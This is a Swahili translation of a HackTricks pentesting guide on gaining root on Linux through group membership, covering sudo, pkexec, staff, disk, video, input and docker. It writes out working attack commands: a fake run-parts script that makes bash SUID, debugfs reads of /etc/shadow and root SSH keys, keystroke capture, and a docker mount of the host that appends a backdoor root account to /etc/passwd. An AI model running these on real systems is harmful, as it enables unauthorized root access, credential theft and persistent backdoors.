# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Vikundi Vinavyovutia - Linux Privesc

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Vikundi vya Sudo/Admin

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Mbinu ya 1**

**Wakati mwingine**, sera ya **/etc/sudoers** ya mfumo (au faili iliyojumuishwa kutoka humo) huwa na maingizo kama vile:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Hii inamaanisha kuwa mtumiaji yeyote anayelingana na mojawapo ya maingizo hayo anaweza kutekeleza amri yoyote kama mtumiaji mwingine yeyote lengwa kupitia `sudo` (kwa kuzingatia masharti mengine ya sera).<sup>[[3]](#references)</sup>

Ikiwa ndivyo, ili **kupata haki za root, unaweza kutekeleza tu**:

```
sudo su
```

Ikiwa `sudo -l` inaruhusu matumizi yenye vikwazo ya `adduser` yenye jina la mtumiaji pekee, angalia ikiwa inaunda kikundi msingi chenye jina hilo hilo ambacho bado hakipo. Akaunti mpya katika kikundi hicho inaweza kupata haki iwapo sera inayotumika ya sudoers tayari inaziruhusu kwa `%group`; hakikisha tabia ya kuunda kikundi na kanuni ya kikundi kabla ya kuichukulia hii kuwa njia ya kupandisha haki. Kuunda akaunti hubadilisha mfumo, kwa hiyo kagua sera kwanza.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Mbinu ya 2

Tafuta faili zote za SUID na uangalie ikiwa kuna faili ya mfumo **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Ikiwa **pkexec ni faili ya SUID**, inaweza kutekeleza programu kama mtumiaji mwingine tu pale polkit inapoidhinisha kitendo kilichoombwa; biti ya SUID pekee haihakikishi kupata haki za root. Kagua sera iliyosakinishwa na uidhinishaji wa kipindi lengwa badala ya kudhani kuwa uanachama katika **sudo** au **admin** unatosha.<sup>[[4]](#references)[[5]](#references)</sup>

Kwa njia tofauti ya [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), hakikisha kwanza kuwa `pkexec` ni faili inayoweza kutekelezwa, **inayomilikiwa na root na yenye SUID** . Faili ya mfumo iliyosakinishwa bila biti hiyo si njia ya ndani ya kupandisha haki kupitia SUID iliyoelezwa kwenye ushauri wa usalama. Mfuatano wa toleo la awali ni kidokezo tu: usambazaji unaweza [kurudisha marekebisho kwenye matoleo ya zamani ya vifurushi](https://ubuntu.com/security/CVE-2021-4034), kwa hiyo kagua kifurushi cha msambazaji kilichosakinishwa na hatua za kupunguza hatari kabla ya kusema kuwa kina hatari.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) ni njia tofauti ya polkit: mbio ya uidhinishaji wa D-Bus, si hitilafu ya SUID ya `pkexec`. Kagua kifurushi cha polkit cha msambazaji kilichosakinishwa na ikiwa kitendo cha D-Bus chenye haki za juu kinachoweza kufikiwa kinaweza kufanya mabadiliko yanayofaa; njia ya kuunda akaunti pia inahitaji huduma inayofaa kama AccountsService, na ufikiaji wa sudo kwa kikundi chochote kipya hutegemea sera ya sudo inayotumika. Toleo lililoripotiwa la polkit au huduma iliyosakinishwa pekee ni dalili tu, hasa pale ambapo wasambazaji [wanarudisha marekebisho kwenye matoleo ya zamani](https://access.redhat.com/security/cve/cve-2021-3560). Uchunguzi usiobadilisha hali ya mfumo haupaswi kuanzisha mbio hiyo.

Kwenye usambazaji ambao bado unatumia mfumo wa zamani wa Local Authority, kagua kanuni zake za vikundi kwa kutumia:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Majina ya vikundi husika na mipangilio chaguomsingi hutofautiana kulingana na usambazaji; kikundi kinafaa hapa tu ikiwa sera ya ndani inakitaja.<sup>[[5]](#references)</sup>

Ili **kupata haki za root unaweza kutekeleza**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Ukijaribu kutekeleza **pkexec** na ukapata **hitilafu** hii:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Katika kipindi cha SSH kisicho na wakala wa uthibitishaji aliyesajiliwa, `pkexec` inaweza kushindwa kwa hitilafu hii hata kama sera ingeruhusu kitendo hicho; nyaraka za polkit zinaeleza `pkttyagent` kuwa wakala wa uthibitishaji wa maandishi kwa vipindi visivyo vya kompyuta ya mezani. Tabia halisi hutegemea toleo na usambazaji, kwa hiyo thibitisha sera ya eneo husika na usanidi wa wakala. Suluhisho la muda lililoripotiwa kwa baadhi ya matoleo ya NixOS hutumia **vipindi 2 tofauti vya SSH**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

ACL inayomnyima akaunti moja ufikiaji wa `su` hudhibiti programu hiyo inayoweza kutekelezwa, si kila njia ya kutekeleza kitendo kilichoidhinishwa na msimamizi. Ikiwa kitambulisho cha msimamizi kimefichuliwa kwa njia nyingine, kagua iwapo sera inayotumika ya polkit inaruhusu kitendo tofauti kama vile kuanzisha huduma ya muda ya mfumo kupitia `systemd-run`, ni kitambulisho kipi kinachokubaliwa na wakala wa uthibitishaji, na huduma itakayotokana nayo itatumia kitambulisho kipi. [Polkit hutofautisha uthibitishaji kama mmiliki wa kipindi na kama msimamizi](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), ilhali [systemd-run inaweza kuomba huduma ya muda kutoka kwa meneja wa mfumo](https://systemd.io/CONTROL_GROUP_INTERFACE/). Ingizo katika historia, amri iliyosakinishwa, au faili ya sera inayosomeka pekee havithibitishi ruhusa au uhalali wa kitambulisho; ukaguzi usiotekeleza vitendo haupaswi kuwasilisha vitambulisho au kuanzisha kitengo.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Kikundi cha Wheel

Wakati mwingine sera ya sudoers inaweza pia kuwa na ingizo hili:

```
%wheel	ALL=(ALL:ALL) ALL
```

Hii inamaanisha kuwa mtumiaji yeyote anayelingana na ingizo hilo anaweza kutumia amri yoyote kama mtumiaji lengwa yeyote kupitia `sudo` (kwa kuzingatia sehemu nyingine za sera).<sup>[[3]](#references)</sup>

Ikiwa ndivyo, ili **upate ruhusa za root, tekeleza tu**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Kikundi cha Shadow

Kwenye mifumo ambayo ruhusa zake zinaruhusu, watumiaji katika kikundi cha **shadow** wanaweza **kusoma** **/etc/shadow**; thibitisha ruhusa na ACL halisi kwenye mfumo lengwa:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Kwa hiyo, soma faili na ujaribu **kuvunja baadhi ya heshi**.

Jambo la haraka kuhusu hali ya kufuli wakati wa kuchunguza heshi:
- Maingizo yenye `!` au `*` kwa kawaida hayaruhusu kuingia kwa nenosiri kwa njia shirikishi.
- `!hash` humaanisha kuwa nenosiri lilifungwa; vibambo vilivyosalia huwakilisha sehemu ya nenosiri kabla halijafungwa.
- Sehemu yenye `*` si heshi halali ya `crypt(3)` na huzuia kuingia kwa nenosiri la UNIX; usihitimishe kutokana nayo iwapo nenosiri lilikuwa limewekwa hapo awali.
Hii husaidia kuainisha akaunti hata wakati kuingia moja kwa moja kumezuiwa.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Kikundi cha Staff

**staff**: Huwaruhusu watumiaji kuongeza marekebisho ya ndani kwenye mfumo (`/usr/local`) bila kuhitaji haki za root (kumbuka kuwa programu zinazoweza kutekelezwa katika `/usr/local/bin` zimo katika kigezo cha PATH cha mtumiaji yeyote, na zinaweza "kuchukua nafasi" ya programu zinazoweza kutekelezwa katika `/bin` na `/usr/bin` zenye jina lilelile). Linganisha na kikundi cha "adm", kinachohusiana zaidi na ufuatiliaji/usalama.<sup>[[2]](#references)[[7]](#references)</sup>

Katika usanidi wa Debian ambapo `/usr/local/bin` hutangulia `/usr/bin` katika `PATH` (kama ilivyo kwenye mifano hapa chini), amri isiyoainisha njia kamili hutatuliwa kwa kutumia nakala ya `/usr/local/bin` kwanza; thibitisha `PATH` inayotumika kwenye mfumo lengwa.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Ikiwa mchakato wenye ruhusa za juu utatafuta amri isiyoainisha njia kamili kupitia `/usr/local/bin` inayoweza kuandikwa, kubadilisha amri hiyo kunaweza kuitekeleza kwa kutumia ruhusa za mchakato huo; thibitisha njia halisi na kichochezi kabla ya kufanya majaribio.

Kwenye mifumo ya Ubuntu, `pam_motd` huendesha hati zinazoweza kutekelezwa kupitia `run-parts --lsbsysinit` kama root wakati wa kuingia; kazi za cron zinaweza pia kutumia `run-parts`, lakini hili hutegemea usambazaji na usanidi.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Katika kuingia kwa SSH kwa mara ya kwanza, `pspy` inaweza kusaidia kuthibitisha ikiwa njia hii inatumika kwenye mfumo lengwa; inaweza kuona mistari ya amri za michakato bila ruhusa za root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Itumie vibaya**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Kikundi cha Diski

Uanachama katika kikundi cha **disk** unaweza kutoa ufikiaji wa moja kwa moja kwa vifaa vya block na mara nyingi huwa **karibu sawa na ufikiaji wa root**; Debian hukieleza kuwa kwa kiasi kikubwa ni sawa na root, lakini thibitisha ruhusa halisi za kifaa na mpangilio wa hifadhi kwenye mfumo lengwa.<sup>[[7]](#references)</sup>

Njia za kawaida za vifaa ni pamoja na `/dev/sd*`, lakini NVMe na mipangilio mingine ya hifadhi hutumia majina tofauti.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` hufanya kazi kwenye mifumo ya faili ya ext2/ext3/ext4; njia kama `/root` na `/etc/shadow` zilizotajwa hapo juu ni faili ndani ya mfumo wa faili uliofunguliwa, ilhali hoja ya pili ya `dump` ni njia ya kutoa faili kwenye mfumo asilia wa faili.<sup>[[8]](#references)</sup> Kwa mfano, hii hutoa `/tmp/asd1.txt` kutoka kwenye mfumo wa faili uliofunguliwa na kuiweka kwenye `/tmp/asd2.txt` katika mfumo asilia wa faili:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Chaguo la `-w` hufungua mfumo wa faili kwa ruhusa za kusoma na kuandika, na amri ya `write` hunakili faili asilia hadi kwenye mfumo wa faili uliofunguliwa. Epuka kulitumia kwenye mfumo wa faili uliounganishwa na unaotumika, kwa sababu mabadiliko ya moja kwa moja yanaweza kuharibu mfumo wa faili; ikiwezekana, fanyia kazi taswira ya nje ya mtandao.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Kikundi cha Video

Kwa kutumia amri ya `w` unaweza kujua **nani ameingia kwenye mfumo** , na itaonyesha matokeo kama yafuatayo.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Ingizo la **tty1** hubainisha koni pepe ya kwanza ya Linux; lenyewe halithibitishi kuwa mtumiaji yupo mbele ya mashine, hasa katika kontena au mazingira mengine.<sup>[[21]](#references)</sup>

Kwenye mifumo inayowezesha kusoma kifaa cha framebuffer, uanachama katika kikundi cha **video** unaweza kutoa ufikiaji wa kifaa hicho. Kiolesura cha Linux framebuffer kinaeleza `/dev/fb0` kuwa kifaa cha kumbukumbu kinachoweza kusomwa na kunakiliwa ili kupata picha ya skrini; njia ya `/sys/class/graphics/fb0/virtual_size` inapatikana tu pale sifa hiyo ya fbdev sysfs ipo, kwa hiyo kagua mfumo lengwa kwanza.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Ikiwa toleo lililosakinishwa la **GIMP** lina chaguo la kuingiza data ghafi, fungua **`screen.raw`** kwa kutumia chaguo hilo; uwezo na vidhibiti hutofautiana kulingana na toleo na programu-jalizi.<sup>[[22]](#references)</sup>

![Kikundi cha Diski - Kikundi cha Video: Ili kufungua picha ghafi, unaweza kutumia GIMP; chagua faili ya screen.raw na uchague Raw image data kama aina ya faili](<../../../images/image (463).png>)

Weka Upana na Urefu wa picha ili vilingane na vipimo vya framebuffer; jaribu miundo ya pikseli/Aina za Picha zinazopatikana hadi matokeo yaweze kusomeka.<sup>[[9]](#references)</sup>

![Kikundi cha Diski - Kikundi cha Video: Kisha badilisha Upana na Urefu vilingane na vilivyotumika kwenye skrini na ujaribu Aina tofauti za Picha (kisha uchague inayoonyesha skrini vizuri zaidi)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Kikundi cha Ingizo

Kwenye mifumo inayoruhusu kikundi cha `input` kusoma vifaa vya matukio ya kibodi, mwanachama anaweza kuona mibofyo ghafi ya vitufe kutoka kwenye kifaa hicho. Kagua hali halisi ya ruhusa na ACL kwanza: kiti cha ndani kinachotumika kinaweza kupata ufikiaji kupitia ACL ya `uaccess` badala yake, na jina la kikundi pekee halihakikishi ufikiaji.<sup>[[23]](#references)[[24]](#references)</sup>

Tafuta kidhibiti cha `eventX` cha kibodi, thibitisha kuwa akaunti ya sasa inaweza kusoma nodi yake, kisha fuatilia jaribio fupi lililoidhinishwa kwa kutumia `evtest`. **Usitumie** `--grab`: huchukua ufikiaji wa kipekee na inaweza kuzuia programu nyingine kupokea ingizo.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` huripoti misimbo ya vitufe badala ya maandishi kamili: thamani ya `1` ni kubonyeza, `0` ni kuachia, na `2` ni kurudia. Hii inaweza kufichua vitufe vilivyoandikwa katika kipindi kingine kwa kutumia kibodi hiyo halisi, ikiwemo taarifa za kuingia, lakini yenyewe haitoi ufikiaji wa root. Kijenzi cha kompyuta ya mezani hakiondoi ufikiaji wa faili ghafi ya kifaa.<sup>[[25]](#references)</sup>

Kwa ukaguzi mpana zaidi wa utambulisho na vipindi, tazama [watumiaji na vipindi](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Kikundi cha Root

Uanachama katika kikundi cha **root** haukupi UID ya root, lakini faili zinazoweza kuandikwa na kikundi na zinazomilikiwa na `root` bado zinaweza kuwa muhimu ikiwa huduma au maktaba zenye upendeleo huzitumia. Thibitisha ruhusa halisi za faili na namna linavyotumiwa kabla ya kulichukulia kama njia ya kuongeza upendeleo.

**Angalia faili ambazo wanachama wa root wanaweza kurekebisha**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Kikundi cha Docker

Uanachama katika kikundi cha `docker` hutoa ufikiaji wa kiwango cha root kwa daemon ya Docker katika usakinishaji wa kawaida unaotumia root. Kwa kuwa viunganishi vya bind mount huruhusu kusoma na kuandika kwa chaguomsingi, mtumiaji anayeweza kudhibiti daemon hiyo anaweza kupachika `/` ya mfumo mwenyeji ndani ya kontena na kurekebisha faili za mwenyeji; hili kwa vitendo humpa root kwenye mfumo mwenyeji.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Uanachama wa kikundi huenda usilingane kati ya `/etc/group`, `/etc/gshadow`, na tokeni ya mchakato wa sasa. Ikiwa mtumiaji hayupo kwenye `id -nG` lakini `newgrp docker` inafanikiwa, angalia kikundi kinachoonyeshwa na `id` kwenye ganda jipya na ujaribu kama soketi ya Docker inaweza kuandikiwa kweli na inaendesha daemon inayotumia root. Jina la kikundi pekee halithibitishi udhibiti wa mfumo mwenyeji. Weka kikomo kwa uchunguzi wowote wa kiotomatiki wa `newgrp` ili ombi la nenosiri lisikwamishe uorodheshaji.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Mwishowe, ikiwa hupendi mapendekezo yoyote ya awali, au hayafanyi kazi kwa sababu fulani (firewall ya API ya Docker?), unaweza kujaribu **kuendesha kontena lenye upendeleo na kutoroka kutoka humo** kama ilivyoelezwa hapa:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Ikiwa una ruhusa za kuandika kwenye soketi ya Docker, soma [**chapisho hili kuhusu jinsi ya kuongeza upendeleo kwa kutumia vibaya soketi ya Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Kikundi cha lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Kikundi cha Adm

Kwa kawaida **wanachama** wa kikundi cha **`adm`** wana ruhusa ya **kusoma faili za kumbukumbu** zilizo ndani ya _/var/log/_.\
Kwa hiyo, ikiwa umemvamia mtumiaji aliye katika kikundi hiki, hakika unapaswa **kuchunguza kumbukumbu**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Vikundi vya Backup / Operator / lp / Mail

Vikundi hivi vina maana maalum kulingana na huduma na usambazaji. Debian inaeleza `backup` kwa ajili ya kukabidhiwa kazi za kuhifadhi nakala/kurejesha, `lp` kwa daemoni za printa, na `mail` kwa `/var/mail`; kwa hiyo, kagua ruhusa za ndani kabla ya kuchukulia uanachama kama njia ya kupata upendeleo.<sup>[[7]](#references)</sup>

Mara nyingi huwa **njia za kugundua vitambulisho vya kuingia** badala ya njia za moja kwa moja za kupata root:
- **backup**: inaweza kufichua hifadhi za kumbukumbu zenye usanidi, funguo, nakala za hifadhidata au tokeni.
- **operator**: ufikiaji wa kiutendaji unaotegemea jukwaa, ambao unaweza kuvuja data nyeti ya wakati wa utekelezaji.
- **lp**: foleni/maeneo ya muda ya uchapishaji yanaweza kuwa na maudhui ya hati.
- **mail**: hifadhi za barua pepe zinaweza kufichua viungo vya kuweka upya, OTP na vitambulisho vya ndani.

Chukulia uanachama hapa kama tukio la kufichuka kwa data lenye thamani ya juu, kisha fuatilia matumizi tena ya nywila/tokeni.

## <span class="translation-source-anchor" id="auth-group"></span>Kikundi cha auth

Kwenye OpenBSD, S/Key inapowekwa, `/etc/skey` humilikiwa na `root:auth` na ufikiaji wa rekodi zake unahitaji kikundi cha `auth`; Rekodi za YubiKey huhifadhiwa katika `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Usanidi hatarishi wa OpenBSD 6.6 ukiwa na S/Key au YubiKey iliyowezeshwa uliwaruhusu watumiaji wa ndani wenye haki za `auth` kupata mamlaka ya root; Qualys inaeleza sharti la awali na mlolongo wa unyonyaji, na PoC iliyounganishwa inatekeleza hilo.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Uthibitishaji wa pkexec/pkttyagent bila kipindi cha GUI (tatizo la NixOS #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups - Wiki ya Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Kurasa za mwongozo za Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Mwongozo wa marejeleo wa polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Mwongozo wa marejeleo wa polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Kitabu cha kulinda Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Ukurasa wa mwongozo wa Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Kifaa cha bafa ya fremu — Nyaraka za Kiini cha Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Kurasa za mwongozo za Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Kurasa za mwongozo za Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — Ufuatiliaji fiche wa michakato ya Linux bila mamlaka maalum](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Dhibiti Docker kama mtumiaji asiye root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Kuendesha kontena — Nyaraka za Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — Kurasa za mwongozo za OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — Kurasa za mwongozo za OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Udhaifu wa uthibitishaji katika OpenBSD — Ushauri wa usalama wa Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC ya unyonyaji wa ndani](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Vifaa vilivyotengewa nambari na Linux (toleo la 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Uingizaji na Uhamishaji wa Picha — Nyaraka za GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Maelekezo kuhusu ruhusa za kifaa cha beep — Vyanzo vya Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — Mwongozo wa systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Misimbo ya matukio ya ingizo — Nyaraka za kernel ya Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Kurasa za mwongozo za Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
